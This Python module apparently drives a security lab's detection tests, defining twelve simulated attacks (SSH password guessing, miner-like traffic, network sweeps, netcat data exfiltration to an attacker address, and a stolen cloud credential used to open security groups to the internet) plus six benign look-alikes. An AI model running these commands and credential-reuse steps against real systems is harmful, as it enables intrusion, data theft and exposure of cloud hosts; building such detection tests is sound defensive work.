"""Twelve attacks and six harmless near misses.

Nothing here is dangerous outside the lab: the miner only talks like one, the stolen data is
random bytes, and the guessed password is the public default of the CirrOS test image.
"""

from __future__ import annotations

import contextlib
import http.client
import json
import socket
import threading
import time
from typing import ClassVar
from urllib.parse import urlsplit

import paramiko
import yaml

from secauto.simulations.lab import GROUP_PREFIX, Lab
from secauto.simulations.monitor import Monitor

BACKDOOR = f"{GROUP_PREFIX}backdoor"
PASSWORD = "gocubsgo"  # noqa: S105 - CirrOS ships with this, and says so on its login screen


class Simulation:
    name: ClassVar[str]
    scenario: ClassVar[str]
    attack: ClassVar[bool] = True
    beat: ClassVar[float | None] = None

    def __init__(self, lab: Lab):
        self.lab = lab
        self.monitor = Monitor(self.beat)
        self.problem = ""
        """Why this run proves nothing, if it does not."""
        self._stop = threading.Event()
        self._sockets: list = []

    def prepare(self) -> None:
        """Set the scene. Nothing here is part of the attack."""

    def begin(self) -> None:
        """The activity itself. Runs in its own thread until it ends or is stopped."""
        raise NotImplementedError

    def start(self) -> float:
        started = time.time()
        threading.Thread(target=self._run, name=self.name, daemon=True).start()
        return started

    def _run(self) -> None:
        try:
            self.begin()
        except (OSError, EOFError, paramiko.SSHException):
            if not self._stop.is_set():
                self.monitor.failure(time.time())
        except Exception as error:
            self.problem = f"{type(error).__name__}: {error}"

    def stop(self) -> None:
        self._stop.set()
        for s in self._sockets:
            if isinstance(s, socket.socket):
                # Closing alone keeps the port busy while another thread waits on the socket.
                with contextlib.suppress(OSError):
                    s.shutdown(socket.SHUT_RDWR)
            s.close()

    # --- Helpers ----------------------------------------------------------------------------

    def listen(self, port: int, on_data, address: str | None = None) -> None:
        """A server on the attacker's side. `on_data` gets each chunk received."""
        server = socket.create_server((address or self.lab.attacker, port), backlog=64)
        self._sockets.append(server)

        def serve(connection):
            with connection:
                while not self._stop.is_set() and (data := connection.recv(65536)):
                    on_data(data)

        def accept():
            while not self._stop.is_set():
                try:
                    connection, _ = server.accept()
                except OSError:
                    return
                self._sockets.append(connection)
                threading.Thread(target=self._quiet, args=(serve, connection), daemon=True).start()

        threading.Thread(target=accept, daemon=True).start()

    @staticmethod
    def _quiet(function, *args) -> None:
        # A cut connection is what containment looks like.
        with contextlib.suppress(OSError):
            function(*args)

    def alive(self, _data: bytes = b"") -> None:
        self.monitor.success(time.time())

    def login(self, password: str) -> paramiko.SSHClient | None:
        """One password attempt from the attacker's address."""
        raw = socket.create_connection(
            (self.lab.address, 22), timeout=5, source_address=(self.lab.attacker, 0)
        )
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())  # noqa: S507 - attacker's side
        try:
            client.connect(
                self.lab.address,
                username="cirros",
                password=password,
                sock=raw,
                look_for_keys=False,
                allow_agent=False,
                timeout=5,
            )
        except paramiko.AuthenticationException:
            client.close()
            return None
        self._sockets.append(client)
        return client


# --- SSH brute force --------------------------------------------------------------------------


class SshBruteForce(Simulation):
    scenario = "ssh_bruteforce"
    beat = 0.2
    guesses = 8
    pause = 0.0

    def prepare(self):
        self.lab.allow_in(22)

    def begin(self):
        for i in range(self.guesses):
            self.login(f"guess-{i}")
            self._stop.wait(self.pause)
        session = self.login(PASSWORD)
        _, output, _ = session.exec_command("while :; do echo x; sleep 0.2; done")
        for _ in output:
            self.alive()


class SshBruteForceFast(SshBruteForce):
    name = "ssh_bruteforce_fast"


class SshBruteForceSlow(SshBruteForce):
    name = "ssh_bruteforce_slow"
    guesses = 7
    pause = 3.0


class SshTypos(SshBruteForce):
    """Someone mistypes a password three times, then gets it right."""

    name = "control_ssh_typos"
    attack = False
    guesses = 3
    pause = 1.0


# --- Cryptominer ------------------------------------------------------------------------------


class Miner(Simulation):
    scenario = "cryptominer"
    beat = 0.3
    process = "xmrig"
    port = 3333

    def prepare(self):
        self.listen(self.port, self.alive)

    def begin(self):
        hello = '{"id":1,"method":"mining.subscribe","params":["sim/1.0"]}'
        share = '{"id":2,"method":"mining.submit","params":["sim","job","00"]}'
        self.lab.plant(
            "pool-client",
            f"( echo '{hello}'; while :; do echo '{share}'; sleep 0.3; done ) "
            f"| nc {self.lab.attacker} {self.port}",
        )
        self.lab.plant(self.process, "while :; do :; done")


class MinerPlain(Miner):
    name = "cryptominer_plain"


class MinerDisguised(Miner):
    """Named like a kernel thread, on a port that looks like a web service."""

    name = "cryptominer_disguised"
    process = "kworker"
    port = 8443


class BusyJob(Miner):
    """A heavy but honest batch job that reports progress to a web service."""

    name = "control_busy_job"
    attack = False
    process = "batch-job"
    port = 8443

    def begin(self):
        progress = '{"id":1,"method":"login","job":"report","done":10}'
        self.lab.plant(
            "reporter",
            f"( while :; do echo '{progress}'; sleep 0.3; done ) | nc {self.lab.attacker} {self.port}",
        )
        self.lab.plant(self.process, "while :; do :; done")


# --- Lateral movement -------------------------------------------------------------------------


class Lateral(Simulation):
    scenario = "lateral_movement"
    report_port = 9001

    def prepare(self):
        self._tried = 0.0
        self._peer = self.lab.peer_address()
        self.listen(self.report_port, self._report)

    def _report(self, data: bytes) -> None:
        for word in data.split():
            if word == b"try":
                self._tried = time.time()
            elif word == b"ok":
                self.alive()
            elif word == b"no":
                self.monitor.failure(self._tried)

    def begin(self):
        self.lab.plant(
            "foothold",
            (
                f"( while :; do echo try; if nc -w 1 {self._peer} 22 </dev/null 2>/dev/null | grep -q SSH; "
                f"then echo ok; else echo no; fi; sleep 0.1; done ) | nc {self.lab.attacker} {self.report_port}"
            ),
        )
        self.lab.plant("scan", self.scan())

    def scan(self) -> str:
        raise NotImplementedError


class LateralHostSweep(Lateral):
    name = "lateral_host_sweep"

    def scan(self):
        prefix = self._peer.rsplit(".", 1)[0]
        return (
            f"i=10; while [ $i -lt 250 ]; do nc -w 1 {prefix}.$i 22 </dev/null >/dev/null 2>&1 & "
            "i=$((i + 1)); [ $((i % 10)) = 0 ] && sleep 1; done; wait"
        )


class LateralPortSweep(Lateral):
    name = "lateral_port_sweep"

    def scan(self):
        return (
            f"i=20; while [ $i -lt 250 ]; do nc -w 1 {self._peer} $i </dev/null >/dev/null 2>&1 & "
            "i=$((i + 1)); [ $((i % 10)) = 0 ] && sleep 1; done; wait"
        )


class NormalInternalUse(Lateral):
    """An application talking to the one internal machine it depends on, on three ports."""

    name = "control_internal_use"
    attack = False

    def scan(self):
        return (
            f"while :; do for p in 22 80 443; do nc -w 1 {self._peer} $p </dev/null >/dev/null 2>&1; "
            "done; sleep 1; done"
        )


# --- Data exfiltration ------------------------------------------------------------------------


class Exfiltration(Simulation):
    scenario = "data_exfiltration"
    beat = 0.5
    port = 8443
    megabytes = 8

    def destination(self) -> str:
        return self.lab.attacker

    def prepare(self):
        self.listen(self.port, self.alive, address=self.destination())

    def begin(self):
        self.lab.plant(
            "collect",
            f"dd if=/dev/urandom of=/tmp/sim-data bs=1M count={self.megabytes} 2>/dev/null; {self.send()}",
        )

    def send(self) -> str:
        """One long connection, kept busy."""
        return f"( while :; do cat /tmp/sim-data; sleep 0.3; done ) | nc {self.destination()} {self.port}"


class ExfiltrationBulk(Exfiltration):
    name = "exfiltration_bulk"


class ExfiltrationChunks(Exfiltration):
    """The same data in small pieces, each on its own connection."""

    name = "exfiltration_chunks"

    def send(self):
        return (
            f"while :; do dd if=/tmp/sim-data bs=512k count=1 2>/dev/null "
            f"| nc -w 1 {self.destination()} {self.port}; sleep 0.2; done"
        )


class ApprovedBackup(Exfiltration):
    """The same transfer, to the address backups are meant to go to."""

    name = "control_backup"
    attack = False

    def destination(self):
        return self.lab.settings.detection.approved_destinations[0]


# --- Stolen credential ------------------------------------------------------------------------


class StolenCredential(Simulation):
    scenario = "stolen_credential"

    def prepare(self):
        self._group = self.lab.allow_in(443)
        self._port = self.lab.cloud.vm(self.lab.vm).ports[0]
        self._made: list[str] = []

    def begin(self):
        stolen = yaml.safe_load(self.lab.run(f"cat {self.lab.credential.path}"))["clouds"]["webapp"]["auth"]
        token = self._token(stolen)
        self.change(token)
        while not self._stop.wait(0.2):
            began = time.time()
            status, _ = self._neutron(token, "GET", "/v2.0/networks")
            if status == 200:
                self.alive()
                continue
            # The thief has the credential, not just a token, so the obvious next move is a new login.
            try:
                token = self._token(stolen)
            except PermissionError:
                self.monitor.failure(began)

    def change(self, token: str) -> None:
        raise NotImplementedError

    def _open_to_world(self, token: str, group: str, low: int, high: int | None = None) -> None:
        self._must(
            token,
            "POST",
            "/v2.0/security-group-rules",
            {
                "security_group_rule": {
                    "security_group_id": group,
                    "direction": "ingress",
                    "protocol": "tcp",
                    "port_range_min": low,
                    "port_range_max": high or low,
                    "remote_ip_prefix": "0.0.0.0/0",
                }
            },
        )

    def _must(self, token: str, method: str, path: str, body: dict) -> dict:
        status, answer = self._neutron(token, method, path, body)
        if status not in (200, 201):
            raise RuntimeError(f"the attacker's {method} {path} got {status}")
        return answer

    def _token(self, auth: dict) -> str:
        url = urlsplit(auth["auth_url"])
        body = {
            "auth": {
                "identity": {
                    "methods": ["application_credential"],
                    "application_credential": {
                        "id": auth["application_credential_id"],
                        "secret": auth["application_credential_secret"],
                    },
                }
            }
        }
        status, headers = self._request(url.hostname, url.port, "POST", "/v3/auth/tokens", body)
        if status != 201:
            raise PermissionError(f"login got {status}")
        return headers["X-Subject-Token"]

    def _neutron(self, token: str, method: str, path: str, body: dict | None = None):
        status, _ = self._request("10.20.0.250", 9696, method, path, body, token)
        return status, self._body

    def _request(self, host, port, method, path, body=None, token=None):
        connection = http.client.HTTPConnection(host, port, timeout=5, source_address=(self.lab.attacker, 0))
        headers = {"Content-Type": "application/json"} | ({"X-Auth-Token": token} if token else {})
        connection.request(method, path, json.dumps(body) if body else None, headers)
        answer = connection.getresponse()
        text = answer.read()
        self._body = json.loads(text) if text and answer.status < 300 else {}
        connection.close()
        return answer.status, answer.headers


class StolenCredentialOpensSsh(StolenCredential):
    name = "credential_opens_ssh"

    def change(self, token):
        self._open_to_world(token, self._group, 22)


class StolenCredentialSwapsGroups(StolenCredential):
    """Adds a wide-open group to the VM instead of editing an existing one."""

    name = "credential_swaps_groups"

    def change(self, token):
        made = self._must(token, "POST", "/v2.0/security-groups", {"security_group": {"name": BACKDOOR}})
        group = made["security_group"]["id"]
        self._open_to_world(token, group, 1, 65535)
        self._must(
            token,
            "PUT",
            f"/v2.0/ports/{self._port.id}",
            {"port": {"security_groups": [*self._port.group_ids, group]}},
        )


class WorkloadUsesItsCredential(StolenCredential):
    """The workload itself reads its credential and makes the same change, from its own address."""

    name = "control_own_credential"
    attack = False

    def begin(self):
        auth = self.lab._webapp_cloud()["auth"]
        neutron = "http://10.20.0.250:9696/v2.0/security-group-rules"
        login = json.dumps(
            {
                "auth": {
                    "identity": {
                        "methods": ["application_credential"],
                        "application_credential": {
                            "id": auth["application_credential_id"],
                            "secret": auth["application_credential_secret"],
                        },
                    }
                }
            }
        )
        rule = json.dumps(
            {
                "security_group_rule": {
                    "security_group_id": self._group,
                    "direction": "ingress",
                    "protocol": "tcp",
                    "port_range_min": 8444,
                    "port_range_max": 8444,
                    "remote_ip_prefix": "10.30.0.1/32",
                }
            }
        )
        output = self.lab.run(
            f"cat {self.lab.credential.path} >/dev/null; "
            f"t=$(curl -s -i -H 'Content-Type: application/json' -d '{login}' "
            f"{auth['auth_url']}/auth/tokens | tr -d '\\r' | awk 'tolower($1) == \"x-subject-token:\" {{print $2}}'); "
            f"curl -s -o /dev/null -w '%{{http_code}}' -H \"X-Auth-Token: $t\" "
            f"-H 'Content-Type: application/json' -d '{rule}' {neutron}"
        )
        if output.strip() == "201":
            self.alive()


# --- Exposed admin service --------------------------------------------------------------------


class ExposedAdmin(Simulation):
    scenario = "exposed_admin"
    ports = (8080, 8080)
    source = "0.0.0.0/0"
    visitor: str | None = None

    def prepare(self):
        self.lab.plant("admin-panel", "nc -lk -p 8080 -e /bin/echo admin-panel")
        self.lab.allow_in(*self.ports, source=self.source)

    def begin(self):
        while not self._stop.wait(0.2):
            began = time.time()
            if self._visit(self.visitor or self.lab.attacker):
                self.alive()
            else:
                self.monitor.failure(began)

    def _visit(self, source: str) -> bool:
        try:
            with socket.create_connection(
                (self.lab.address, 8080), timeout=1, source_address=(source, 0)
            ) as s:
                return b"admin" in s.recv(100)
        except OSError:
            return False


class ExposedAdminPort(ExposedAdmin):
    name = "exposed_admin_port"


class ExposedAdminRange(ExposedAdmin):
    """The admin port is hidden inside a wide range."""

    name = "exposed_admin_range"
    ports = (8000, 9000)


class RestrictedAdminPort(ExposedAdmin):
    """The same service, open only to the operators, who use it while an outsider knocks."""

    name = "control_restricted_admin"
    attack = False
    source = "10.30.0.1/32"
    visitor = "10.30.0.1"

    def _visit(self, source):
        if super()._visit(self.lab.attacker):
            raise AssertionError("the outsider reached a restricted port")
        return super()._visit(source)


ATTACKS: list[type[Simulation]] = [
    SshBruteForceFast,
    SshBruteForceSlow,
    MinerPlain,
    MinerDisguised,
    LateralHostSweep,
    LateralPortSweep,
    ExfiltrationBulk,
    ExfiltrationChunks,
    StolenCredentialOpensSsh,
    StolenCredentialSwapsGroups,
    ExposedAdminPort,
    ExposedAdminRange,
]
CONTROLS: list[type[Simulation]] = [
    SshTypos,
    BusyJob,
    NormalInternalUse,
    ApprovedBackup,
    WorkloadUsesItsCredential,
    RestrictedAdminPort,
]
